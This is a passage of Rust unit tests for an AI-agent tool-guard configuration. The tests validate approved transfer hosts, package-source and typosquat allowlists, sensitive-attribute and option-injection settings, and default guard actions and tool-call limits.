        assert!(repo.covers("github.com", None, "acme/app"));
        assert!(repo.covers("github.com", None, "acme/app.git"));
        assert!(!repo.covers("github.com", None, "acme/app2"));
        // Subdomains, ports, buckets.
        let sub = d("*.example.net");
        assert!(sub.covers("a.b.example.net", None, "x"));
        assert!(!sub.covers("example.net", None, "x"));
        assert!(!sub.covers("badexample.net", None, "x"));
        let port = d("git.example.com:2222/team");
        assert!(port.covers("git.example.com", Some(2222), "team/x"));
        assert!(!port.covers("git.example.com", None, "team/x"));
        assert!(!port.covers("git.example.com", Some(22), "team/x"));
        assert!(d("s3://acme-backups").covers("acme-backups", None, "x/y"));
        assert!(d("[2001:db8::1]:8443").covers("2001:db8::1", Some(8443), ""));
        for bad in [
            "",
            " ",
            "*",
            "*.",
            "*.com",
            "*.KR.",
            "https://*.io/x",
            "a.*.example.com",
            "host:port",
            "host/a b",
            "host/../x",
            "host?x=1",
            "host#x",
            "https:///x",
            "@/x",
        ] {
            assert!(TransferDestination::parse(bad).is_err(), "{bad:?}");
        }
        let c = ToolGuardConfig {
            approved_transfer_hosts: vec!["github.com/acme".into(), "*".into()],
            ..Default::default()
        };
        assert_eq!(c.validate().len(), 1);
        assert_eq!(c.approved_transfer_destinations().len(), 1);
    }

    #[test]
    fn wildcards_over_shared_domains() {
        // A whole top-level domain is refused, in both lists.
        let c = ToolGuardConfig {
            approved_transfer_hosts: vec!["*.com".into(), "github.com/acme".into()],
            packages: PackageTrustConfig {
                approved_sources: vec!["*.io".into()],
                ..Default::default()
            },
            ..Default::default()
        };
        let e = c.validate();
        assert_eq!(e.len(), 2, "{e:?}");
        assert!(e.iter().all(|e| e.contains("not `*.com`")), "{e:?}");
        // The subdomains of a shared domain are a warning.
        let c = ToolGuardConfig {
            approved_transfer_hosts: vec![
                "*.github.io".into(),
                "*.co.kr".into(),
                "*.git.example.com".into(),
                "acme.github.io".into(),
            ],
            packages: PackageTrustConfig {
                approved_sources: vec!["*.s3.amazonaws.com".into()],
                ..Default::default()
            },
            ..Default::default()
        };
        assert!(c.validate().is_empty());
        let w: Vec<String> = c
            .warnings()
            .into_iter()
            .filter(|w| w.contains("shared"))
            .collect();
        assert_eq!(w.len(), 3, "{w:?}");
        assert!(
            w[0].contains("*.github.io") && w[1].contains("*.co.kr"),
            "{w:?}"
        );
        assert!(
            w[2].starts_with("tool_guard.packages.approved_sources"),
            "{w:?}"
        );
    }

    #[test]
    fn repository_transfer_settings() {
        let c: ToolGuardConfig = serde_yaml::from_str(
            "repository_private: false\napproved_transfer_hosts: [github.com/acme]\nunapproved_remote: block\n",
        )
        .unwrap();
        assert!(!c.repository_private);
        assert_eq!(c.unapproved_remote, GuardAction::Block);
        assert!(c.validate().is_empty() && c.warnings().is_empty());
        let d = ToolGuardConfig::default();
        assert!(d.repository_private && d.approved_transfer_hosts.is_empty());
        assert_eq!(d.unapproved_remote, GuardAction::Alert);
        // Without a list the alert has nothing to compare with.
        let c = ToolGuardConfig {
            unapproved_remote: GuardAction::Block,
            ..Default::default()
        };
        assert_eq!(c.warnings().len(), 1);
    }

    #[test]
    fn package_settings() {
        let d = ToolGuardConfig::default();
        assert_eq!(d.packages, PackageTrustConfig::default());
        assert_eq!(d.packages.typosquat, GuardAction::Alert);
        assert!(d.packages.allowed.is_empty());
        let c: ToolGuardConfig = serde_yaml::from_str(
            "packages:
  typosquat: block
  allowed:
    pypi: [acme-*, Internal_Tool]
    npm: ['@acme/*', left-pad]
    go: [example.com/acme/*]
",
        )
        .unwrap();
        assert_eq!(c.packages.typosquat, GuardAction::Block);
        assert_eq!(c.packages.allowed.npm, ["@acme/*", "left-pad"]);
        assert!(!c.packages.allowed.is_empty());
        assert!(c.validate().is_empty() && c.warnings().is_empty());
        // A registry the section does not know is refused.
        for yaml in [
            "packages: { allowed: { pip: [x] } }",
            "packages: { typo_squat: off }",
        ] {
            assert!(
                serde_yaml::from_str::<ToolGuardConfig>(yaml).is_err(),
                "{yaml}"
            );
        }
        // Names or globs with a letter or a digit.
        let c = ToolGuardConfig {
            packages: PackageTrustConfig {
                allowed: PackageAllowlist {
                    npm: ["*", "@*/*", "a b", "", "@acme/*"]
                        .map(String::from)
                        .to_vec(),
                    crates: vec!["x".repeat(215)],
                    ..Default::default()
                },
                ..Default::default()
            },
            ..Default::default()
        };
        let e = c.validate();
        assert_eq!(e.len(), 5, "{e:?}");
        assert!(e[0].starts_with("tool_guard.packages.allowed.npm: \"*\""));
        assert!(e[4].starts_with("tool_guard.packages.allowed.crates:"));
        // The list has nothing to do while the check is off.
        let c: ToolGuardConfig =
            serde_yaml::from_str("packages: { typosquat: off, allowed: { crates: [acme_*] } }")
                .unwrap();
        assert_eq!(c.warnings().len(), 1);
        assert!(c.validate().is_empty());
    }

    #[test]
    fn package_strict_settings() {
        assert_eq!(
            PackageTrustConfig::default().require_known,
            GuardAction::Off
        );
        let c: ToolGuardConfig = serde_yaml::from_str(
            "packages: { require_known: block, typosquat: off, allowed: { go: [example.com/acme/*] } }",
        )
        .unwrap();
        assert_eq!(c.packages.require_known, GuardAction::Block);
        // The list serves the strict mode too.
        assert!(c.validate().is_empty() && c.warnings().is_empty());
        let c: ToolGuardConfig = serde_yaml::from_str(
            "packages: { typosquat: off, allowed: { go: [example.com/acme/*] } }",
        )
        .unwrap();
        assert_eq!(
            c.warnings(),
            ["tool_guard.packages: typosquat and require_known are off, allowed is unused"]
        );
        assert!(
            serde_yaml::from_str::<ToolGuardConfig>("packages: { require_known: maybe }").is_err()
        );
    }

    #[test]
    fn package_answer_settings() {
        assert_eq!(PackageTrustConfig::default().answers, GuardAction::Alert);
        let c: ToolGuardConfig = serde_yaml::from_str("packages: { answers: off }").unwrap();
        assert_eq!(c.packages.answers, GuardAction::Off);
        assert!(c.validate().is_empty());
        // An answer is reported, never blocked.
        let c: ToolGuardConfig = serde_yaml::from_str("packages: { answers: block }").unwrap();
        assert_eq!(
            c.validate(),
            ["tool_guard.packages.answers: alert or off (an answer is not blocked)"]
        );
    }

    #[test]
    fn package_source_settings() {
        let d = PackageTrustConfig::default();
        assert_eq!(d.source, GuardAction::Alert);
        assert!(d.approved_sources.is_empty());
        let c: ToolGuardConfig = serde_yaml::from_str(
            "packages:
  source: block
  approved_sources: [pypi.example.com, 'https://npm.example.com/', github.com/acme]
",
        )
        .unwrap();
        assert_eq!(c.packages.source, GuardAction::Block);
        assert_eq!(c.packages.approved_source_destinations().len(), 3);
        assert!(c.validate().is_empty() && c.warnings().is_empty());
        // Entries as approved_transfer_hosts takes them.
        let c = ToolGuardConfig {
            packages: PackageTrustConfig {
                approved_sources: vec!["*".into(), "host/../x".into(), "example.com".into()],
                ..Default::default()
            },
            ..Default::default()
        };
        let e = c.validate();
        assert_eq!(e.len(), 2, "{e:?}");
        assert!(e[0].starts_with("tool_guard.packages.approved_sources: \"*\""));
        assert_eq!(c.packages.approved_source_destinations().len(), 1);
        // A separate list: approving a source approves no destination.
        assert!(c.approved_transfer_destinations().is_empty());
        let c: ToolGuardConfig =
            serde_yaml::from_str("packages: { source: off, approved_sources: [example.com] }")
                .unwrap();
        assert_eq!(c.warnings().len(), 1);
    }

    #[test]
    fn sensitive_attribute_settings() {
        let d = ToolGuardConfig::default();
        assert_eq!(d.sensitive_attributes, GuardAction::Alert);
        assert!(d.sensitive_attributes_allowed_tools.is_empty());
        let c: ToolGuardConfig = serde_yaml::from_str(
            "sensitive_attributes: block\nsensitive_attributes_allowed_tools: [hr_*, mcp__crm__update_contact]\n",
        )
        .unwrap();
        assert_eq!(c.sensitive_attributes, GuardAction::Block);
        assert!(c.validate().is_empty() && c.warnings().is_empty());
        // Names or globs, as in the other tool lists.
        let c = ToolGuardConfig {
            sensitive_attributes_allowed_tools: vec!["*".into(), "hr tool".into()],
            ..Default::default()
        };
        let e = c.validate();
        assert_eq!(e.len(), 2, "{e:?}");
        assert!(e[0].starts_with("tool_guard.sensitive_attributes_allowed_tools:"));
    }

    #[test]
    fn option_injection_setting() {
        assert_eq!(
            ToolGuardConfig::default().option_injection,
            GuardAction::Alert
        );
        for (yaml, want) in [
            ("option_injection: block\n", GuardAction::Block),
            ("option_injection: off\n", GuardAction::Off),
        ] {
            let c: ToolGuardConfig = serde_yaml::from_str(yaml).unwrap();
            assert_eq!(c.option_injection, want);
            assert!(c.validate().is_empty() && c.warnings().is_empty());
        }
    }

    #[test]
    fn defaults_from_yaml() {
        let c: ToolGuardConfig = serde_yaml::from_str("enabled: true").unwrap();
        assert_eq!(c.lethal_trifecta, GuardAction::Block);
        assert_eq!(c.tainted_external_calls, GuardAction::Alert);
        assert!(c.capability_heuristics);
        assert_eq!(c, ToolGuardConfig::default());
        // defaults that do not block normal agent work
        assert_eq!(c.invalid_arguments, GuardAction::Alert);
        assert_eq!(c.private_url_arguments, GuardAction::Alert);
        assert_eq!(c.max_tool_calls_per_response, 64);
        assert_eq!(c.max_tool_calls_action, GuardAction::Block);
        assert_eq!(
            (c.max_tool_rounds, c.max_tool_rounds_action),
            (500, GuardAction::Alert)
        );
        // explicit 0.1.0 values keep their meaning
        let old: ToolGuardConfig = serde_yaml::from_str(
            "invalid_arguments: block
private_url_arguments: block
max_tool_calls_per_response: 16
max_tool_rounds: 32
config_write_guard: { action: block }
",
        )
        .unwrap();
        assert_eq!(old.invalid_arguments, GuardAction::Block);
        assert_eq!(old.private_url_arguments, GuardAction::Block);
        assert_eq!(old.max_tool_calls_per_response, 16);
        assert_eq!(old.max_tool_rounds, 32);
    }
}
